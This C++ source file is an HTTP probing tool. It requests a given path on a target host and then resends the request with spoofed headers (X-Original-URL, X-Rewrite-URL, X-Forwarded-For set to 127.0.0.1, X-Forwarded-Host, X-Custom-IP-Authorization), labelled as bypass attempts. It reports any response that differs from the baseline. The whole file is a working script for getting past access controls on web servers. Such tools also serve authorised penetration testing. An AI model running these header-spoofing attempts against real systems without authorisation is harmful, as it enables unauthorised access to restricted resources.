#include <arpa/inet.h>
#include <iostream>
#include <netdb.h>
#include <sstream>
#include <string>
#include <sys/socket.h>
#include <unistd.h>
#include <vector>

struct HeaderSet {
    std::string label;
    std::vector<std::pair<std::string, std::string>> headers;
};

static int connectTo(const std::string &host, int port) {
    struct addrinfo hints {};
    struct addrinfo *res = nullptr;
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;

    std::string portStr = std::to_string(port);
    if (getaddrinfo(host.c_str(), portStr.c_str(), &hints, &res) != 0) {
        return -1;
    }

    int sock = -1;
    for (auto rp = res; rp != nullptr; rp = rp->ai_next) {
        sock = socket(rp->ai_family, rp->ai_socktype, rp->ai_protocol);
        if (sock == -1) continue;
        if (connect(sock, rp->ai_addr, rp->ai_addrlen) == 0) break;
        close(sock);
        sock = -1;
    }
    freeaddrinfo(res);
    return sock;
}

static std::pair<int, size_t> requestWithHeaders(const std::string &host, int port, const std::string &path,
                                                  const std::vector<std::pair<std::string, std::string>> &extra) {
    int sock = connectTo(host, port);
    if (sock < 0) return {-1, 0};

    std::ostringstream req;
    req << "GET " << path << " HTTP/1.0\r\nHost: " << host << "\r\n";
    for (auto &h : extra) {
        req << h.first << ": " << h.second << "\r\n";
    }
    req << "Connection: close\r\n\r\n";

    std::string reqStr = req.str();
    if (write(sock, reqStr.c_str(), reqStr.size()) < 0) {
        close(sock);
        return {-1, 0};
    }

    char buf[8192];
    std::string response;
    ssize_t n;
    while ((n = read(sock, buf, sizeof(buf))) > 0) {
        response.append(buf, (size_t)n);
    }
    close(sock);

    int status = 0;
    sscanf(response.c_str(), "HTTP/%*d.%*d %d", &status);

    auto bodyPos = response.find("\r\n\r\n");
    size_t bodyLen = (bodyPos != std::string::npos) ? response.size() - bodyPos - 4 : 0;

    return {status, bodyLen};
}

int main(int argc, char **argv) {
    if (argc < 3) {
        std::cerr << "usage: " << argv[0] << " <host> <path> [port]" << std::endl;
        return 1;
    }

    std::string host = argv[1];
    std::string path = argv[2];
    int port = argc > 3 ? std::atoi(argv[3]) : 80;

    std::vector<HeaderSet> variants = {
        {"baseline (no extra headers)", {}},
        {"X-Original-URL bypass attempt", {{"X-Original-URL", path}}},
        {"X-Rewrite-URL bypass attempt", {{"X-Rewrite-URL", path}}},
        {"X-Forwarded-For localhost spoof", {{"X-Forwarded-For", "127.0.0.1"}}},
        {"X-Forwarded-Host spoof", {{"X-Forwarded-Host", "internal.local"}}},
        {"X-Custom-IP-Authorization spoof", {{"X-Custom-IP-Authorization", "127.0.0.1"}}},
    };

    auto baseline = requestWithHeaders(host, port, path, {});
    std::cout << "baseline: status=" << baseline.first << " bodyLen=" << baseline.second << std::endl;

    for (auto &v : variants) {
        auto result = requestWithHeaders(host, port, path, v.headers);
        bool differs = (result.first != baseline.first || result.second != baseline.second);
        std::cout << v.label << ": status=" << result.first << " bodyLen=" << result.second
                  << (differs ? "  <-- DIFFERS FROM BASELINE" : "") << std::endl;
    }

    return 0;
}
